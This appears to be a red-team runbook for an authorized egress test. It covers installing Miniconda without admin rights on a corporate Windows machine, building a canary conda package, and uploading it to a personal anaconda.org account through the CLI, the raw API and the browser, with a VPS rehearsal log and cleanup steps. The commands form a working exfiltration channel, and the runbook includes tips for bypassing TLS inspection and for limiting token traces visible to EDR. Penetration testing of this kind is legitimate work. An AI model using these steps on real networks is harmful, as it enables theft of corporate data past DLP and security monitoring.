# Anaconda Cloud exfil / egress channel

Landing infra (ours): free **anaconda.org** personal account (personal email,
NEVER the corporate one). Token = `https://anaconda.org/<USER>/settings/access`
-> New token -> scopes **api: read + write**, expiry 7 days. Treat like a SAS:
never store a live token in notes, revoke after the test.

Differential vs Azure run: same target box, but conda domains are *developer
allow-list candidates* — the interesting finding is which leg (CDN download,
API upload, web UI) the proxy/DLP allows or blocks.

## Prereqs (you, once)
1. Create account at anaconda.org (verify email).
2. Create the token (settings/access). Username below = <USER>, token = <TOKEN>.

## P1 — Ingress probe: pull 162 MB binary from repo.anaconda.com (target, cmd)
    curl -L -o %TEMP%\miniconda.exe https://repo.anaconda.com/miniconda/Miniconda3-latest-Windows-x86_64.exe
    dir %TEMP%\miniconda.exe
Expected good size ~162,500,512 B. curl.exe uses the Windows cert store, so
corporate TLS-interception CA is trusted here. A block/fail = report content.

## P2 — Per-user no-admin install + conda egress (target)
OPTION A (winget, manifest-verified 2026-12-02): user scope = /InstallationType=JustMe,
winget adds /S. Its InstallerUrl hits repo.anaconda.com directly -> winget
succeeding IS the P1 evidence. VPS downloaded same .exe, sha256 matches manifest:
    winget install --id Anaconda.Miniconda3 --exact --scope user --accept-package-agreements --accept-source-agreements
    rem locate install (default JustMe dir):
    dir /b "%USERPROFILE%\Miniconda3\Scripts\conda.exe" 2>nul || dir /b "%LOCALAPPDATA%\miniconda3\Scripts\conda.exe" 2>nul
    rem optional integrity: certutil -hashfile "%USERPROFILE%\Miniconda3\Uninstall-Miniconda3.exe"  ... or trust winget's own sha check
    rem sha256 reference: c147ac9b3ec8af9c1f5de8e99f9326064f1af3451fda0dab07f273eccbb74f1c (162500512 B)
OPTION B (manual curl, keeps P1 as explicit direct-download test):
    curl -L -o %TEMP%\miniconda.exe https://repo.anaconda.com/miniconda/Miniconda3-latest-Windows-x86_64.exe
    dir %TEMP%\miniconda.exe
    start /wait "" %TEMP%\miniconda.exe /InstallationType=JustMe /RegisterPython=0 /S /D=%LOCALAPPDATA%\MC
Then (both options):
    set MC=%USERPROFILE%\Miniconda3        (or %LOCALAPPDATA%\MC for option B)
    %MC%\Scripts\conda.exe --version       (expect conda 26.9.4 = rehearsed version)
    %MC%\Scripts\conda.exe install -y --override-channels -c conda-forge anaconda-client conda-build
Notes (all verified on VPS, worth reporting):
- conda >= 25 hits a **ToS wall** on the `defaults` channel
  (CondaToSNonInteractiveError). Silent install *already accepted the TOS by
  default* — compliance finding. Workaround used: --override-channels -c conda-forge.
- conda/anaconda-client use **certifi**, not the Windows store -> corporate MITM
  = SSL verify failure. Fix = export corp CA, `conda config --set ssl_verify <path>`
  (or `false` — and report that it was even possible).
- Miniconda base ships `conda-anaconda-telemetry` + `anaconda-anon-usage` ->
  the install itself phones home to Anaconda. Disclosure point for DLP scope.
- New Miniconda python may drop a broken certifi path (`.../certifi/cacert.pem`
  invalid) -> `python -m pip install --force-reinstall certifi` if TLS errors
  look like "file not found".

## P3 — Build the canary "project" (target)
Create %USERPROFILE%\proj\recipe\canary.txt and meta.yaml with notepad (echo
would mangle the %VAR%s):

canary.txt:  EXFIL CANARY - corporate target box - marker WIN-CHNL-YYYYMMDD - fake-secret ...
meta.yaml:
    package:
      name: exfilcanary
      version: "1.0"
    build:
      number: 0
      script: |
        mkdir %PREFIX%\share\exfilcanary
        copy %RECIPE_DIR%\canary.txt %PREFIX%\share\exfilcanary\
    about:
      summary: Egress test canary - authorized engagement only

    %MC%\Scripts\conda.bat build %USERPROFILE%\proj\recipe --override-channels -c conda-forge
Artifact: %MC%\conda-bld\win-64\exfilcanary-1.0-0.conda
    certutil -hashfile %MC%\conda-bld\win-64\exfilcanary-1.0-0.conda SHA256

## P4 — Egress CLI: authenticated upload to OUR anaconda.org (target)
    %MC%\Scripts\anaconda.exe -t <TOKEN> upload %MC%\conda-bld\win-64\exfilcanary-1.0-0.conda
Success line ends: "Upload complete" + https://anaconda.org/<USER>/exfilcanary
- Do NOT run `anaconda login` on target (leaves token artifacts in %USERPROFILE%
  \.continuum). One-shot -t keeps artifacts to the process log. EDR may still see
  the token in the command line -> short expiry + revoke after.
- api.anaconda.org is Cloudflare-fronted; a corporate proxy that allows the CDN
  (P1/P2) often allows the API too — that gap is the finding.

## P4b — Raw-API probe (no conda install needed, locked-down box)
    curl -s -X POST "https://api.anaconda.org/stage/<USER>/probe/1.0/probe.txt" -H "Authorization: token <TOKEN>" -H "Content-Type: application/json" -d "{\"distribution_type\":\"conda\",\"description\":\"\",\"attrs\":{},\"dependencies\":null,\"channels\":[\"main\"],\"sha256\":\"0000000000000000000000000000000000000000000000000000000000000000\"}"
HTTP 200 + {"post_url":...,"dist_id":...} = authenticated API egress confirmed.
(HTTP 401 + same JSON error = route reached Anaconda, token bad. 403/deny page =
proxy blocked. Bogus token returned `{"error":"Authorization token is no longer
valid"}` from VPS — shape verified.) Full upload via curl = stage -> multipart
POST to returned post_url (S3) -> POST /commit/... — needs JSON parsing that
cmd.exe lacks; use CLI for the real push.

## P5 — Egress WEB: same file via browser (target)
In the corporate browser: log in to anaconda.org -> "+" -> Upload -> drag
exfilcanary-1.0-0.conda -> public. Screenshot result. Web UI travels through the
browser proxy config (PAC/certs) — may differ from curl/CLI. Allowed-CLI-but-
blocked-web (or vice versa) = differential finding.

## P6 — Reverse channel (supply-chain angle)
    %MC%\Scripts\conda.bat install -y --override-channels -c https://conda.anaconda.org/<USER>/main exfilcanary
If IT does not flag conda installing packages straight from a random personal
channel, that is the ingress half of the story.

## Verify (VPS — no token needed while package is public)
    curl -s https://api.anaconda.org/package/<USER>/exfilcanary
    curl -s https://api.anaconda.org/package/<USER>/exfilcanary | grep -o "https://conda.anaconda.org/[^\"]*"
    curl -sL -o /tmp/win.conda "<first URL from that list>"
    sha256sum /tmp/win.conda            # must equal target certutil output
Recover the embedded canary (verified on VPS for the linux artifact):
    cd /tmp && rm -rf ext && mkdir ext && cd ext && unzip -q /tmp/win.conda
    /root/tools/miniconda3/bin/python - <<'EOF'
    import zstandard, tarfile, io, glob
    d=zstandard.ZstdDecompressor()
    with open(glob.glob('pkg-*.tar.zst')[0],'rb') as f:
        with d.stream_reader(f) as r, tarfile.open(fileobj=r) as t:
            print(t.extractfile('share/exfilcanary/canary.txt').read().decode())
    EOF

## Cleanup (engagement end)
    %MC%\Scripts\anaconda.exe -t <TOKEN> remove <USER>/exfilcanary/1.0/exfilcanary-1.0-0.conda
- Revoke token at settings/access; delete any probe channels/packages.
- rmdir /s /q %LOCALAPPDATA%\MC  and  rd /s /q %USERPROFILE%\proj  on target.
- Keep or delete the anaconda.org account per engagement rules.

## Rehearsal record — VPS 2026-12-02 (pre-target, per standing rule)
- Miniconda3 -> /root/tools/miniconda3 (conda 26.9.4); anaconda-client 1.16.0,
  conda-build 26.9.1 from conda-forge (ToS wall on defaults, see P2).
- Built exfilcanary-1.0-0.conda, marker ANACONDA-CHNL-20261202, sha256 of
  canary.txt: 6ec5accb...1abee9c (payload/canary.txt).
- `anaconda -t BOGUS upload <pkg>` -> "Using Anaconda API: https://api.anaconda.org"
  then "Unauthorized: ('Authorization token is no longer valid', 401)" — full
  flow OK, token is the only open variable.
- curl stage-route with bogus token -> 401 JSON (route verified; unauthenticated
  POST -> 404; anonymous reads api.anaconda.org/package + conda.anaconda.org
  repodata -> 200).
- Local extraction of the .conda -> canary.txt recovered intact.
STATUS: operator side READY. Awaiting user's anaconda.org account + write token,
then target-side P1-P6.
